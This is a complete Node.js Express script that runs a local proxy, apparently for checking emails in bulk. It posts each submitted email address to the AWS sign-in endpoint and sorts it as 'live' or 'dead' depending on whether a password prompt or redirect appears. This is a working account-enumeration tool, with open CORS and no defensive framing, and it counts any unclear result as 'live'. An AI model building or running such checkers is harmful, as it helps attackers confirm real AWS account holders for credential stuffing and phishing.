const express = require('express');
const fetch = require('node-fetch');
const app = express();

app.use(express.json());
app.use((req, res, next) => {
    res.header('Access-Control-Allow-Origin', '*');
    res.header('Access-Control-Allow-Headers', 'Origin, X-Requested-With, Content-Type, Accept');
    next();
});

app.post('/check-email', async (req, res) => {
    const { email } = req.body;
    if (!email) return res.status(400).json({ error: 'Email required' });

    const formData = new URLSearchParams();
    formData.append('action', 'login');
    formData.append('account', '');
    formData.append('username', email);
    formData.append('client_id', 'arn:aws:signin:::console');
    formData.append('redirect_uri', 'https://console.aws.amazon.com/');

    try {
        const response = await fetch('https://signin.aws.amazon.com/signin', {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: formData.toString(),
            redirect: 'manual'
        });
        const text = await response.text();
        const location = response.headers.get('location') || '';

        if (text.includes('does not exist') || text.includes('No AWS account found')) {
            return res.json({ status: 'dead', detail: 'Account does not exist' });
        }
        if (text.includes('password') || location.includes('password') || text.includes('Enter your password')) {
            return res.json({ status: 'live', detail: 'Account exists (password prompt)' });
        }
        if (location.includes('console.aws.amazon.com')) {
            return res.json({ status: 'live', detail: 'Account exists (console redirect)' });
        }
        return res.json({ status: 'live', detail: 'Account exists (likely)' });
    } catch (err) {
        res.json({ status: 'error', detail: err.message });
    }
});

app.listen(3000, () => console.log('Proxy running on port 3000'));